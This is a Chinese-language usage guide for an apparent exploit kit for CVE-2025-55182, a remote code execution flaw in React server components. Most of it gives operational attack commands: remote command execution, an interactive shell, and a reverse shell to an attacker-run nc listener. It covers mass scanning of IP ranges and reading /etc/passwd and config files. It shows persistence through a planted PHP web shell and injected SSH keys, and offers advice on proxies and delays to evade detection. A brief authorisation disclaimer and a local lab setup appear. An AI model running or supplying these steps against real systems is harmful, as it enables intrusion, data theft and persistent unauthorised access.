# CVE-2025-55182 使用指南

## 快速开始

### 安装

```bash
# 克隆仓库
git clone https://github.com/hujiaozhuzhu/gju.git
cd gju

# 安装依赖
pip install -r requirements.txt
```

### 单目标测试

```bash
# 执行单个命令
python exploit/cve_2025_55182.py -u http://localhost:3000 -c "whoami"
```

### 交互式Shell

```bash
# 进入交互式Shell
python exploit/cve_2025_55182.py -u http://target.com --shell
```

## 详细使用

### 命令行选项

```bash
python exploit/cve_2025_55182.py -h
```

#### 主要选项

- `-u, --url` - 目标URL (必需)
- `-c, --cmd` - 要执行的命令 (默认: id)
- `-s, --shell` - 进入交互式Shell模式
- `-r, --reverse` - 建立反向Shell (格式: IP:PORT)
- `-v, --verbose` - 详细输出模式
- `--ua` - 自定义User-Agent

### 使用示例

#### 1. 命令执行

执行单个命令并在目标服务器上显示输出：

```bash
# 基础信息收集
python exploit/cve_2025_55182.py -u http://target.com -c "whoami"
python exploit/cve_2025_55182.py -u http://target.com -c "uname -a"
python exploit/cve_2025_55182.py -u http://target.com -c "cat /etc/os-release"

# 文件读取
python exploit/cve_2025_55182.py -u http://target.com -c "cat /etc/passwd"
python exploit/cve_2025_55182.py -u http://target.com -c "ls -la /tmp"
python exploit/cve_2025_55182.py -u http://target.com -c "find /var/www -name '*.php'"
```

#### 2. 交互式Shell

获取完全交互的命令行界面：

```bash
python exploit/cve_2025_55182.py -u http://target.com --shell
```

**交互式Shell功能**：
- 命令历史（上/下箭头）
- Tab补全（部分支持）
- 清屏 (`clear`)
- 帮助 (`help`)
- 退出 (`exit` 或 `quit`)

**常用命令**：
```bash
# 在交互式Shell中
> whoami              # 查看当前用户
> pwd                 # 查看当前目录
> ls -la              # 列出文件
> cat file.txt         # 查看文件内容
> ps aux              # 查看运行进程
> netstat -tlnp        # 查看网络连接
> history             # 查看命令历史
> clear               # 清空屏幕
> exit                # 退出Shell
```

#### 3. 反向Shell

建立持久的反向Shell连接：

```bash
# 1. 在攻击者机器上监听
nc -lvnp 4444

# 2. 发送反向Shellpayload
python exploit/cve_2025_55182.py -u http://target.com --reverse 192.168.1.5:4444

# 3. 连接建立后，获得完全的Shell访问
```

**反向Shell优势**：
- 持久连接
- 更好的终端体验
- 支持文件传输
- 更容易的横向移动

#### 4. 自定义配置

使用自定义User-Agent：

```bash
python exploit/cve_2025_55182.py -u http://target.com --ua "Mozilla/5.0 (compatible; ExploitBot/1.0)"
```

启用详细输出以调试：

```bash
python exploit/cve_2025_55182.py -u http://target.com -v
```

## 批量扫描

### 扫描目标列表

创建目标文件：

```bash
cat > targets.txt << EOF
192.168.1.10:3000
192.168.1.11:3000
192.168.1.12:3000
http://10.0.0.5:3000
http://example.com:3000
EOF
```

运行批量扫描：

```bash
python exploit/batch_scanner.py -f targets.txt
```

### 扫描IP范围

#### CIDR格式

```bash
# 扫描整个/24网络
python exploit/batch_scanner.py --range 192.168.1.0/24
```

#### 起始-结束格式

```bash
# 扫描特定IP范围
python exploit/batch_scanner.py --range 192.168.1.100-200
```

### 高级批量选项

```bash
# 自定义端口
python exploit/batch_scanner.py --range 192.168.1.0/24 --port 8080

# 多线程扫描（更快）
python exploit/batch_scanner.py -f targets.txt --threads 50

# 增加超时时间
python exploit/batch_scanner.py -f targets.txt --timeout 60

# 保存结果
python exploit/batch_scanner.py -f targets.txt -o scan_results.json
```

## 靶场环境部署

### Docker部署（推荐）

```bash
cd target
docker-compose up -d

# 查看日志
docker-compose logs -f

# 停止服务
docker-compose down
```

### 手动部署

```bash
cd target
npm install
npm run dev
```

访问靶场: `http://localhost:3000`

### 验证靶场

1. **检查服务运行**
   ```bash
   curl http://localhost:3000
   # 应该返回HTML页面
   ```

2. **测试RCE漏洞**
   ```bash
   python exploit/cve_2025_55182.py -u http://localhost:3000 -c "echo 'CVE-2025-55182 confirmed'"
   ```

## 故障排查

### 问题1: "连接超时"

**原因**: 目标不可达或网络问题

**解决方案**:
```bash
# 1. 检查目标是否运行
ping target.com

# 2. 检查端口开放
nmap -p 3000 target.com

# 3. 增加超时时间（在代码中设置）
# 编辑 exploit/cve_2025_55182.py，修改 timeout 参数
```

### 问题2: "目标不存在漏洞"

**原因**: React版本已修复或不是目标应用

**解决方案**:
```bash
# 1. 验证React版本
curl -I http://target.com | grep -i react

# 2. 检查是否为React应用
curl http://target.com/_rsc -X POST -H "Content-Type: application/json" -d '{}'

# 3. 尝试不同的端口或路径
python exploit/cve_2025_55182.py -u http://target.com:8080 -v
```

### 问题3: "Python模块未找到"

**原因**: 缺少依赖

**解决方案**:
```bash
# 重新安装依赖
pip install -r requirements.txt

# 或使用虚拟环境
python3 -m venv venv
source venv/bin/activate
pip install -r requirements.txt
```

### 问题4: "Docker容器无法启动"

**原因**: 端口冲突或配置错误

**解决方案**:
```bash
# 1. 检查端口占用
lsof -i :3000

# 2. 停止冲突的进程
kill -9 $(lsof -t :3000)

# 3. 重新构建并启动
docker-compose down
docker-compose up -d --build

# 4. 查看日志
docker-compose logs
```

## 攻击场景

### 场景1: 信息收集

```bash
# 收集系统信息
python exploit/cve_2025_55182.py -u http://target.com -c "whoami && uname -a && cat /etc/os-release && cat /etc/hosts"
```

### 场景2: 寻找敏感文件

```bash
# 查找配置文件
python exploit/cve_2025_55182.py -u http://target.com -c "find / -name '*.conf' 2>/dev/null"

# 查找数据库文件
python exploit/cve_2025_55182.py -u http://target.com -c "find / -name '*.db' 2>/dev/null"

# 查找备份文件
python exploit/cve_2025_55182.py -u http://target.com -c "find / -name '*backup*' 2>/dev/null"
```

### 场景3: 下载文件

```bash
# Base64编码文件内容
python exploit/cve_2025_55182.py -u http://target.com -c "base64 /etc/passwd"

# 创建临时文件并下载
python exploit/cve_2025_55182.py -u http://target.com -c "cat /etc/passwd > /tmp/passwd.txt && cat /tmp/passwd.txt"
```

### 场景4: 持久化

```bash
# 创建Web Shell
python exploit/cve_2025_55182.py -u http://target.com -c "echo '<?php system(\$_GET[\"cmd\"]); ?>' > /var/www/html/shell.php"

# 创建SSH密钥
python exploit/cve_2025_55182.py -u http://target.com -c "ssh-keygen -t rsa -f /tmp/key -N '' && cat /tmp/key.pub >> ~/.ssh/authorized_keys"
```

## 最佳实践

### 1. 安全测试流程

1. **授权确认**
   - 获得书面授权
   - 明确测试范围
   - 确认测试时间

2. **信息收集**
   - 识别目标应用
   - 确认技术栈
   - 收集IP信息

3. **漏洞验证**
   - 测试漏洞存在性
   - 验证影响范围
   - 评估风险等级

4. **报告发现**
   - 详细记录漏洞
   - 提供复现步骤
   - 建议修复方案

### 2. 道德准则

- ✅ 在授权范围内测试
- ✅ 避免生产数据破坏
- ✅ 及时报告漏洞
- ✅ 尊重隐私和保密
- ✅ 遵守当地法律

### 3. 技术建议

- **使用代理**: 隐藏真实IP
- **随机化UA**: 模拟不同浏览器
- **时间延迟**: 避免检测
- **结果备份**: 保存所有发现

### 4. 文档化

- 记录测试环境
- 保存命令输出
- 截图关键步骤
- 撰写详细报告

## 集成示例

### 与Nmap集成

```bash
# 扫描网络中的React应用
nmap -p 3000 --open --script http-title 192.168.1.0/24 -o react_apps.txt

# 提取目标并测试
grep "title.*React" react_apps.txt | awk '{print "http://"$2":3000"}' > targets.txt
python exploit/batch_scanner.py -f targets.txt
```

### 自动化脚本

```bash
#!/bin/bash
# auto_rce_scan.sh - 自动化RCE扫描

TARGETS_FILE="targets.txt"
OUTPUT_DIR="results_$(date +%Y%m%d_%H%M%S)"

mkdir -p "$OUTPUT_DIR"

echo "开始CVE-2025-55182批量扫描..."
python exploit/batch_scanner.py -f "$TARGETS_FILE" -o "$OUTPUT_DIR/scan.json"

echo "详细测试漏洞目标..."
jq -r '.[] | select(.vulnerable) | .url' "$OUTPUT_DIR/scan.json" | while read url; do
    echo "测试: $url"
    python exploit/cve_2025_55182.py -u "$url" -c "whoami && uname -a" > "$OUTPUT_DIR/$(basename $url).txt"
done

echo "扫描完成！结果保存在: $OUTPUT_DIR"
```

### CI/CD集成

```yaml
# .github/workflows/rce-scan.yml
name: CVE-2025-55182 Security Scan

on:
  schedule:
    - cron: '0 0 * * 0'  # 每周扫描

jobs:
  scan:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v2
      - name: Run RCE scan
        run: |
          pip install -r requirements.txt
          python exploit/batch_scanner.py -f targets.txt -o results.json
      - name: Upload results
        uses: actions/upload-artifact@v2
        with:
          name: rce-scan-results
          path: results.json
```

## 支持和资源

### 文档

- [项目README](../README.md) - 项目总览
- [漏洞分析](vuln_analysis.md) - 技术深度分析
- [防御指南](defense.md) - 修复和安全加固

### 故障排除

如遇问题，请：

1. 查看详细输出 (`-v` 参数)
2. 检查网络连接
3. 验证目标环境
4. 查阅文档

### 社区支持

- GitHub Issues: 报告问题
- Pull Requests: 贡献代码
- Discussion: 技术讨论

---

**记住**: 始终在获得授权的情况下进行安全测试！
